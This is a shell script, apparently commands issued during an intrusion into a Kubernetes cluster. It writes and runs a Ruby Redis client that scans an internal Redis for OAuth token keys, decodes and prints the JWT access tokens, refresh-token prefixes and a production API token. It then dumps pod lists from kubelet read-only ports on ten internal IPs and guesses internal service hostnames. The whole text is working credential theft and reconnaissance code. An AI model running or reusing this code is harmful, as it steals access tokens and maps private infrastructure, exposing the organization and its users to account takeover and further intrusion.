cat > /tmp/r10.rb <<'RB'
require "socket"
require "json"
require "base64"
s = TCPSocket.new("10.235.174.131", 6379)
def rr(s)
  line = s.gets; return nil if line.nil?; t = line[0]; v = line[1..].strip
  case t
  when "+" then v
  when "-" then "ERR:#{v}"
  when ":" then v.to_i
  when "$"; n = v.to_i; return nil if n < 0; s.read(n + 2)[0, n]
  when "*"; n = v.to_i; a = []; n.times { a << rr(s) }; a
  end
end
def cmd(s, *a)
  s.write("*#{a.size}\r\n" + a.map { |x| "$#{x.to_s.bytesize}\r\n#{x}\r\n" }.join)
  rr(s)
end
def scan(s, pat)
  cur = "0"; out = []
  loop do
    r = cmd(s, "SCAN", cur, "MATCH", pat, "COUNT", 2000)
    cur = r[0]; out.concat(r[1]); break if cur == "0"
  end
  out
end
def b64u(x); Base64.urlsafe_decode64(x + "=" * ((4 - x.length % 4) % 4)) rescue ""; end
puts "== oauth:jti tokens"
ks = scan(s, "oauth:jti:*")
puts "count=#{ks.size}"
ks.each do |k|
  v = cmd(s, "GET", k).to_s
  begin
    j = JSON.parse(v)
    at = j["access_token"].to_s
    pl = JSON.parse(b64u(at.split(".")[1])) rescue {}
    puts "AUD=#{pl['aud']} SCOPE=#{pl['scope']} EXP=#{pl['exp']} IAT=#{pl['iat']} SUB=#{pl['sub'].to_s[0,60]} KEYTTL=#{cmd(s,'TTL',k)} RT=#{j['refresh_token'].to_s[0,30]} KEYS=#{j.keys.inspect}"
  rescue => e
    puts "PARSEERR #{k} #{e}"
  end
end
puts "== generated token"
v = cmd(s, "GET", "generated-token-accountsbackend/client/authorize-farmacloud-prod-organizations-api-all").to_s
puts "len=#{v.bytesize} ttl=#{cmd(s,'TTL','generated-token-accountsbackend/client/authorize-farmacloud-prod-organizations-api-all')}"
begin
  at = JSON.parse(v)["access_token"] rescue v
  pl = JSON.parse(b64u(at.split(".")[1])) rescue {}
  puts "PAYLOAD=#{JSON.generate(pl)[0,500]}"
  puts "HDR=#{b64u(at.split('.')[0])}"
rescue => e
  puts "ERR #{e} raw=#{v[0,200]}"
end
puts "== route-marketplace app urls"
mk = scan(s, "route-marketplaceapi*")
puts "mk keys=#{mk.size}"
mk.first(1).each do |k|
  v = cmd(s, "GET", k).to_s
  urls = v.scan(%r{https?://[^"\\]+}).uniq
  puts "URLS=#{urls.inspect[0,2000]}"
end
s.close
RB
ruby /tmp/r10.rb
echo "==== KUBELET"
for ip in 10.17.0.4 10.17.0.35 10.17.0.97 10.17.0.98 10.17.0.99 10.17.0.100 10.17.0.102 10.17.0.113 10.17.0.115 10.17.0.119; do
  code=$(curl -s -m 6 -o /tmp/pods_$ip.json -w "%{http_code}" http://$ip:10255/pods)
  echo "$ip -> $code $(wc -c </tmp/pods_$ip.json 2>/dev/null)"
done
echo "==== DNS guesses"
for h in mcp mcp-prod mcp-farmapolis mcp-productcloud productcloud coreback coreback-api marketplaceapi marketplace-api profileapi billing billing-api appsmith; do
  for ns in prod; do
    ip=$(getent hosts $h.$ns.svc.cluster.local | awk '{print $1}' | head -1)
    echo "$h.$ns => ${ip:-NX}"
  done
done
